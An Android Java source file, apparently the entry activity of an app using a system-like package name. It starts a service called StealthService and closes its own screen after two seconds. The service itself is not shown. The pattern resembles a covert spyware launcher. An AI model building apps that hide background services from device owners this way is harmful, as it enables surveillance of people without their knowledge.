package com.android.djpewpac;
import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.os.Build;
import java.util.Timer;
import java.util.TimerTask;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Intent svc = new Intent(this, StealthService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        new Timer().schedule(new TimerTask() {
            @Override
            public void run() {
                finish();
            }
        }, 2000);
    }
}